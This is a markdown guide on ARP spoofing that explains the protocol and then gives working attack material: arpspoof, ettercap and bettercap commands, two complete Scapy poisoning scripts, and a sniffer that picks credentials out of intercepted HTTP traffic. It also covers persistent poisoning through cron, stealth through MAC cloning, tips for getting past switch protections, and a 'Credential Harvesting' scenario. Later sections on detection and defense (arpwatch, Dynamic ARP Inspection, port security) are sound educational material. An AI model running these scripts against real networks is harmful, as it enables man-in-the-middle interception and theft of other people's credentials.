# 🔄 ARP Spoofing Attacks

Complete guide to understanding, executing, and detecting ARP spoofing attacks.

---

## Table of Contents
- [Understanding ARP](#understanding-arp)
- [ARP Spoofing Mechanism](#arp-spoofing-mechanism)
- [Attack Execution](#attack-execution)
- [Advanced Techniques](#advanced-techniques)
- [Detection Methods](#detection-methods)
- [Defense Strategies](#defense-strategies)

---

## Understanding ARP

### What is ARP?
The Address Resolution Protocol (ARP) maps IP addresses to MAC addresses on local networks. When a device wants to communicate with another IP address on the same network:

1. Device broadcasts: "Who has IP 192.168.1.1? Tell 192.168.1.100"
2. The device with that IP responds: "192.168.1.1 is at MAC aa:bb:cc:dd:ee:ff"
3. Requesting device caches this mapping in its ARP table

### ARP Vulnerabilities
- **No authentication**: Any device can send ARP replies
- **Stateless protocol**: Devices accept unsolicited replies
- **Trust-based**: No verification of ARP response legitimacy
- **Cache poisoning**: Easy to overwrite existing entries

### View ARP Cache
```bash
# Linux
arp -a
ip neigh show

# Windows
arp -a

# Clear ARP cache (Linux)
sudo ip -s -s neigh flush all
```

---

## ARP Spoofing Mechanism

### Attack Flow
```
Normal Communication:
Client [192.168.1.100] <----> Gateway [192.168.1.1]
   MAC: aa:bb:cc:dd:ee:ff        MAC: 11:22:33:44:55:66

After ARP Spoofing:
Client [192.168.1.100] <----> Attacker [192.168.1.50] <----> Gateway [192.168.1.1]
   ARP Cache poisoned:        MAC: 99:88:77:66:55:44        ARP Cache poisoned:
   192.168.1.1 = 99:88:...    (forwards packets)            192.168.1.100 = 99:88:...
```

### Why It Works
1. **Gratuitous ARP**: Devices accept unsolicited ARP replies to update their cache
2. **Last-write-wins**: Most recent ARP reply overwrites previous entries
3. **No verification**: Devices don't validate the sender's authority
4. **Broadcast nature**: ARP announcements affect entire network segment

---

## Attack Execution

### Prerequisites
```bash
# Verify network interface
ifconfig
ip addr show

# Check routing table
ip route show

# Identify targets
nmap -sn 192.168.1.0/24

# Identify gateway
ip route | grep default
```

### Method 1: Using arpspoof (dsniff)

#### Basic Setup
```bash
# Enable IP forwarding (critical!)
echo 1 > /proc/sys/net/ipv4/ip_forward
sysctl -w net.ipv4.ip_forward=1

# Verify forwarding is enabled
cat /proc/sys/net/ipv4/ip_forward
# Should output: 1
```

#### Single Target Attack
```bash
# Poison victim's ARP cache (tell victim you are the gateway)
arpspoof -i eth0 -t 192.168.1.100 192.168.1.1

# In another terminal, poison gateway's ARP cache (tell gateway you are the victim)
arpspoof -i eth0 -t 192.168.1.1 192.168.1.100
```

#### Bidirectional Attack
```bash
# Simultaneous poisoning in both directions
arpspoof -i eth0 -t 192.168.1.100 -r 192.168.1.1
```

#### Multiple Targets
```bash
# Create script for multiple targets
#!/bin/bash
GATEWAY="192.168.1.1"
TARGETS=("192.168.1.100" "192.168.1.101" "192.168.1.102")

for target in "${TARGETS[@]}"; do
    arpspoof -i eth0 -t $target $GATEWAY &
    arpspoof -i eth0 -t $GATEWAY $target &
done
```

### Method 2: Using Ettercap

#### Text-based Interface
```bash
# ARP poisoning with ettercap
ettercap -T -q -i eth0 -M arp:remote /192.168.1.1// /192.168.1.100//

# Explanation:
# -T: Text mode
# -q: Quiet mode
# -i: Interface
# -M: MITM method (arp:remote)
# /IP//: Target specification (empty MAC means any)
```

#### Graphical Interface
```bash
# Launch GUI
ettercap -G

# Steps:
# 1. Sniff → Unified sniffing → Select interface
# 2. Hosts → Scan for hosts
# 3. Hosts → Hosts list
# 4. Select target 1, Add to Target 1
# 5. Select target 2, Add to Target 2
# 6. Mitm → ARP poisoning → Sniff remote connections
# 7. Start → Start sniffing
```

#### With Filter
```bash
# Create filter file: redirect.filter
if (ip.proto == TCP && tcp.dst == 80) {
    msg("HTTP packet intercepted\n");
    if (search(DATA.data, "password")) {
        msg("Password found!\n");
    }
}

# Compile filter
etterfilter redirect.filter -o redirect.ef

# Use filter with ettercap
ettercap -T -q -i eth0 -F redirect.ef -M arp:remote /192.168.1.1// /192.168.1.100//
```

### Method 3: Using Bettercap

#### Interactive Mode
```bash
# Start bettercap
sudo bettercap -iface eth0

# Inside bettercap console:
> net.probe on
> net.show
> set arp.spoof.targets 192.168.1.100
> arp.spoof on
> net.sniff on
```

#### Script Mode
```bash
# Create caplet: arp_spoof.cap
net.probe on
set arp.spoof.targets 192.168.1.100
set arp.spoof.internal true
arp.spoof on
net.sniff on

# Run caplet
sudo bettercap -iface eth0 -caplet arp_spoof.cap
```

#### Advanced Bettercap
```bash
# Target entire subnet
> set arp.spoof.targets 192.168.1.0/24

# Exclude certain IPs
> set arp.spoof.whitelist 192.168.1.1,192.168.1.254

# Enable full-duplex spoofing
> set arp.spoof.fullduplex true

# Custom packet injection
> set net.sniff.filter tcp port 80 or tcp port 443
```

### Method 4: Using Scapy (Python)

#### Basic ARP Spoofing Script
```python
#!/usr/bin/env python3
from scapy.all import *
import time
import sys

def get_mac(ip):
    """Get MAC address for given IP"""
    arp_request = ARP(pdst=ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast/arp_request
    answered = srp(arp_request_broadcast, timeout=1, verbose=False)[0]
    return answered[0][1].hwsrc if answered else None

def spoof(target_ip, spoof_ip):
    """Send spoofed ARP reply"""
    target_mac = get_mac(target_ip)
    if target_mac is None:
        print(f"Could not find MAC for {target_ip}")
        sys.exit(1)
    
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    send(packet, verbose=False)

def restore(destination_ip, source_ip):
    """Restore ARP table to normal"""
    destination_mac = get_mac(destination_ip)
    source_mac = get_mac(source_ip)
    packet = ARP(op=2, pdst=destination_ip, hwdst=destination_mac,
                 psrc=source_ip, hwsrc=source_mac)
    send(packet, count=4, verbose=False)

# Configuration
target_ip = "192.168.1.100"
gateway_ip = "192.168.1.1"

try:
    sent_packets = 0
    while True:
        spoof(target_ip, gateway_ip)  # Tell victim: gateway is at attacker's MAC
        spoof(gateway_ip, target_ip)  # Tell gateway: victim is at attacker's MAC
        sent_packets += 2
        print(f"\r[+] Packets sent: {sent_packets}", end="")
        time.sleep(2)
except KeyboardInterrupt:
    print("\n[!] Restoring ARP tables...")
    restore(target_ip, gateway_ip)
    restore(gateway_ip, target_ip)
    print("[+] ARP tables restored. Exiting.")
```

#### Advanced Scapy Script with Packet Capture
```python
#!/usr/bin/env python3
from scapy.all import *
import threading
import time

class ARPSpoofer:
    def __init__(self, target_ip, gateway_ip, interface):
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        self.interface = interface
        self.target_mac = None
        self.gateway_mac = None
        self.running = False
        
    def get_mac(self, ip):
        arp_request = ARP(pdst=ip)
        broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
        arp_request_broadcast = broadcast/arp_request
        answered = srp(arp_request_broadcast, timeout=2, verbose=False)[0]
        return answered[0][1].hwsrc if answered else None
    
    def spoof(self):
        self.target_mac = self.get_mac(self.target_ip)
        self.gateway_mac = self.get_mac(self.gateway_ip)
        
        if not self.target_mac or not self.gateway_mac:
            print("[!] Could not resolve MAC addresses")
            return
        
        self.running = True
        sent = 0
        
        try:
            while self.running:
                # Poison target
                target_packet = ARP(op=2, pdst=self.target_ip, 
                                   hwdst=self.target_mac, psrc=self.gateway_ip)
                send(target_packet, verbose=False)
                
                # Poison gateway
                gateway_packet = ARP(op=2, pdst=self.gateway_ip,
                                    hwdst=self.gateway_mac, psrc=self.target_ip)
                send(gateway_packet, verbose=False)
                
                sent += 2
                print(f"\r[+] Sent {sent} ARP packets", end="")
                time.sleep(2)
        except KeyboardInterrupt:
            self.stop()
    
    def restore(self):
        print("\n[*] Restoring ARP tables...")
        # Restore target
        target_packet = ARP(op=2, pdst=self.target_ip, hwdst=self.target_mac,
                           psrc=self.gateway_ip, hwsrc=self.gateway_mac)
        send(target_packet, count=5, verbose=False)
        
        # Restore gateway
        gateway_packet = ARP(op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac,
                            psrc=self.target_ip, hwsrc=self.target_mac)
        send(gateway_packet, count=5, verbose=False)
        print("[+] ARP tables restored")
    
    def stop(self):
        self.running = False
        self.restore()

# Packet capture function
def packet_sniffer(interface):
    print("\n[*] Starting packet capture...")
    sniff(iface=interface, store=False, prn=process_packet)

def process_packet(packet):
    if packet.haslayer(HTTPRequest):
        url = packet[HTTPRequest].Host.decode() + packet[HTTPRequest].Path.decode()
        print(f"\n[+] HTTP Request: {url}")
        
        if packet.haslayer(Raw):
            load = packet[Raw].load.decode(errors='ignore')
            keywords = ["username", "password", "login", "email"]
            for keyword in keywords:
                if keyword in load:
                    print(f"[!] Possible credential: {load[:100]}")

# Usage
if __name__ == "__main__":
    target = "192.168.1.100"
    gateway = "192.168.1.1"
    iface = "eth0"
    
    spoofer = ARPSpoofer(target, gateway, iface)
    
    # Start spoofing in thread
    spoof_thread = threading.Thread(target=spoofer.spoof)
    spoof_thread.start()
    
    # Start packet capture
    try:
        packet_sniffer(iface)
    except KeyboardInterrupt:
        spoofer.stop()
```

---

## Advanced Techniques

### Technique 1: Persistent ARP Poisoning
```bash
# Create cron job for persistent poisoning
(crontab -l 2>/dev/null; echo "*/5 * * * * arpspoof -i eth0 -t 192.168.1.100 192.168.1.1 > /dev/null 2>&1") | crontab -
```

### Technique 2: Selective Traffic Interception
```bash
# Only intercept HTTP/HTTPS traffic
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080
iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-port 8443
```

### Technique 3: Combining with DNS Spoofing
```bash
# Start ARP spoofing
arpspoof -i eth0 -t 192.168.1.100 -r 192.168.1.1 &

# Start DNS spoofing
dnsspoof -i eth0 -f hosts.txt
```

### Technique 4: Stealth Mode
```bash
# Reduce ARP packet frequency (less detectable)
# Modify arpspoof source or use custom script with longer delays

# Use MAC address similar to legitimate device
macchanger -m aa:bb:cc:dd:ee:ff eth0
```

---

## Detection Methods

### Method 1: Monitor ARP Cache
```bash
# Watch for changes
watch -n 1 arp -a

# Script to detect changes
#!/bin/bash
while true; do
    arp -a > /tmp/arp_current
    if [ -f /tmp/arp_previous ]; then
        diff /tmp/arp_previous /tmp/arp_current
    fi
    cp /tmp/arp_current /tmp/arp_previous
    sleep 5
done
```

### Method 2: Wireshark Analysis
```
# Wireshark filters for ARP spoofing detection

# Show all ARP traffic
arp

# Show ARP replies only
arp.opcode == 2

# Show gratuitous ARP
arp.isgratuitous

# Detect duplicate IP announcements
arp.duplicate-address-detected

# Look for same IP with different MACs
arp.opcode == 2 && arp.src.proto_ipv4 == 192.168.1.1
```

### Method 3: Using arpwatch
```bash
# Install and configure arpwatch
sudo apt install arpwatch

# Start monitoring
sudo arpwatch -i eth0

# View log
sudo tail -f /var/log/syslog | grep arpwatch
```

### Method 4: Static ARP Entries
```bash
# Set static ARP entry (prevents poisoning)
sudo arp -s 192.168.1.1 aa:bb:cc:dd:ee:ff

# Make permanent (Linux)
echo "192.168.1.1 aa:bb:cc:dd:ee:ff" | sudo tee -a /etc/ethers
```

---

## Defense Strategies

### 1. Dynamic ARP Inspection (DAI)
```
# Cisco Switch Configuration
Switch(config)# ip arp inspection vlan 10
Switch(config)# interface gigabitethernet0/1
Switch(config-if)# ip arp inspection trust
```

### 2. Port Security
```
# Cisco Switch Configuration
Switch(config)# interface gigabitethernet0/2
Switch(config-if)# switchport mode access
Switch(config-if)# switchport port-security
Switch(config-if)# switchport port-security maximum 1
Switch(config-if)# switchport port-security violation shutdown
Switch(config-if)# switchport port-security mac-address sticky
```

### 3. Network Segmentation
- Use VLANs to isolate sensitive systems
- Implement private VLANs for strict isolation
- Deploy firewalls between segments

### 4. Monitoring and Alerting
```bash
# Install XArp for Windows
# Install ArpON for Linux
sudo apt install arpon
sudo arpon -d -i eth0
```

### 5. Encryption
- Use VPNs for all communications
- Enforce HTTPS with HSTS
- Deploy IPsec for network-layer encryption

---

## Troubleshooting

**Problem: ARP spoofing not affecting target**
```bash
# Solution 1: Check IP forwarding
sysctl net.ipv4.ip_forward
# Must return 1

# Solution 2: Verify interface is up
ifconfig eth0 up

# Solution 3: Check firewall rules
iptables -L -n -v
# Ensure traffic is not being dropped
```

**Problem: Target has static ARP entries**
```bash
# Detection: Check if ARP entry changes
arp -a | grep 192.168.1.1

# Limited options:
# - Target other hosts without static entries
# - Focus on different attack vectors
```

**Problem: Managed switches with DAI**
```bash
# Detection: Spoofing fails silently
# Solution: Target unprotected VLANs or ports
# Or escalate to switch compromise
```

---

## Key Indicators of Compromise

### Network Level
- ✓ Duplicate MAC addresses for same IP
- ✓ High volume of gratuitous ARP replies
- ✓ Unusual ARP reply patterns
- ✓ ARP requests without corresponding replies
- ✓ Sudden gateway MAC changes

### Host Level
- ✓ Unexplained ARP cache changes
- ✓ Network performance degradation
- ✓ SSL/TLS certificate warnings
- ✓ Unexpected man-in-the-middle warnings

### Traffic Analysis
- ✓ Packets with wrong source MAC
- ✓ Increased ARP traffic volume
- ✓ Multiple MACs claiming gateway IP
- ✓ ARP storms on the network

---

## Practice Scenarios

### Scenario 1: Credential Harvesting
```bash
# 1. Enable forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# 2. Start ARP spoofing
arpspoof -i eth0 -t 192.168.1.100 -r 192.168.1.1 &

# 3. Capture credentials
ettercap -T -q -i eth0 -M arp:remote /192.168.1.1// /192.168.1.100//

# 4. Save captured data
tcpdump -i eth0 -w capture.pcap 'tcp port 80 or tcp port 443'
```

### Scenario 2: Traffic Analysis
```bash
# 1. Start ARP spoofing
bettercap -iface eth0

# 2. In bettercap:
> set arp.spoof.targets 192.168.1.100
> arp.spoof on
> net.sniff on
> set net.sniff.output capture.pcap
```

---

[← Back to Main](./README.md) | [Next: DNS Spoofing Attacks →](./DNS-Spoofing-Attacks.md)
